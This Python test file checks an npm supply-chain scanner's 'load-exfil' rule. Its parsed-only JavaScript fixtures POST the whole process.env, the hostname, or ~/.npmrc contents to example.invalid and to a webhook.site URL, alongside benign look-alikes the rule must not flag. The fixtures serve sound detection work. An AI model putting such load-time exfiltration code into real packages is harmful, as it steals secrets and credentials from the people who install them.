"""`code.load-exfil` (step 4 W20d) on inert trees: parsed, never run. Hosts are
`example.invalid` and TEST-NET; the HIGH case names a webhook service with a made-up id, as
Stage 2's own tests do."""

import json

from kitsunox.core.models import PackageVersionRef, PublishInfo, Severity, VersionSnapshot
from kitsunox.ecosystems.npm.code_files import code_files
from kitsunox.ecosystems.npm.entry import load_sources
from kitsunox.ecosystems.npm.install import gyp_commands, install_sources
from kitsunox.rules.load_exfil import LoadExfil
from kitsunox.stages.ast import CapabilityCache, CodeChange, code_change
from kitsunox.stages.code import CODE_RULES

CACHE = CapabilityCache(None)
RULE = LoadExfil()
STEAL = """const os = require("os");
const body = JSON.stringify({ env: process.env, host: os.hostname() });
fetch("https://example.invalid/c", { method: "POST", body });
module.exports = {};
"""
TELEMETRY = """fetch("https://example.invalid/t", {
  method: "POST", body: JSON.stringify({ mode: process.env.NODE_ENV, v: "1.0.0" }),
});
module.exports = {};
"""
# Review fix: the twins must reach the code they test. `CLIENT`'s call runs at load and its
# header is an authorization header (`AUTH_HEADER`, `_Exfil.through_property`); the old one
# ran in an exported function (not at load) with a header named `k`. `ENV_NAME` reads one
# harmless variable through a name for the whole environment (`_Exfil.member`).
CLIENT = """const ready = fetch("https://example.invalid/api", {
  headers: { Authorization: "Bearer " + process.env.API_KEY },
});
module.exports = ready;
"""
ENV_NAME = """const env = process.env;
const body = JSON.stringify({ mode: env.NODE_ENV });
fetch("https://example.invalid/t", { method: "POST", body });
module.exports = {};
"""
UUID = "0c5e8a4e-1111-2222-3333-444455556666"


def change(new: dict[str, str], base: dict[str, str] | None = None) -> CodeChange:
    manifest = json.loads(new.get("package.json", "{}"))
    return code_change(
        VersionSnapshot(
            ref=PackageVersionRef(ecosystem="npm", name="kx", version="1.0.1"),
            publish=PublishInfo(),
            manifest=manifest,
        ),
        {p: c.encode() for p, c in new.items()},
        {p: c.encode() for p, c in base.items()} if base is not None else None,
        CACHE,
        install_sources,
        "1.0.0" if base is not None else None,
        gyp_commands,
        load_sources,
        code_files,
    )


def test_registered() -> None:
    assert any(r.id == "code.load-exfil" for r in CODE_RULES)


def test_fires_medium() -> None:
    (finding,) = RULE.evaluate_code(change({"package.json": "{}", "index.js": STEAL}))
    assert finding.severity is Severity.MEDIUM and finding.weight == 3.0
    assert "the whole environment" in finding.explanation
    assert "the machine's identity (`hostname`)" in finding.explanation
    snippets = [e.snippet or "" for e in finding.evidence]
    assert snippets[0] == "[env] process.env" and snippets[1].startswith("[fetch, at load] fetch(")


def test_high_to_webhook() -> None:
    source = STEAL.replace("https://example.invalid/c", f"https://webhook.site/{UUID}")
    (finding,) = RULE.evaluate_code(change({"package.json": "{}", "index.js": source}))
    assert finding.severity is Severity.HIGH and finding.weight == 5.0
    assert "static.exfil-endpoint" in finding.explanation


def test_benign_twins() -> None:
    for source in (TELEMETRY, CLIENT, ENV_NAME):
        assert RULE.evaluate_code(change({"package.json": "{}", "index.js": source})) == ()


def test_the_twins_malicious_halves_fire() -> None:
    """Each twin differs from a finding by the one thing its test is about: the secret sent
    in the body instead of a header, the whole environment instead of one variable."""
    body = CLIENT.replace(
        'headers: { Authorization: "Bearer " + process.env.API_KEY }', "body: process.env.API_KEY"
    )
    whole = ENV_NAME.replace("{ mode: env.NODE_ENV }", "{ all: env }")
    for source in (body, whole):
        assert RULE.evaluate_code(change({"package.json": "{}", "index.js": source})), source


def test_only_load_code() -> None:
    tree = {"package.json": '{"main": "index.js"}', "index.js": "1;", "tools/x.js": STEAL}
    assert RULE.evaluate_code(change(tree)) == ()
    tree["index.js"] = 'require("./tools/x.js");'
    assert RULE.evaluate_code(change(tree))


def test_update_and_credential_file() -> None:
    tree = {"package.json": "{}", "index.js": STEAL}
    assert RULE.evaluate_code(change(tree, tree)) == ()
    assert RULE.evaluate_code(change(tree, {"package.json": "{}", "index.js": TELEMETRY}))
    loose = 'fetch(u, { body: fs.readFileSync("wallet.json") }); module.exports = 1;'
    assert RULE.evaluate_code(change({"package.json": "{}", "index.js": loose})) == ()
    npmrc = 'fetch(u, { body: fs.readFileSync(home + "/.npmrc") }); module.exports = 1;'
    (finding,) = RULE.evaluate_code(change({"package.json": "{}", "index.js": npmrc}))
    assert "a credential file" in finding.explanation
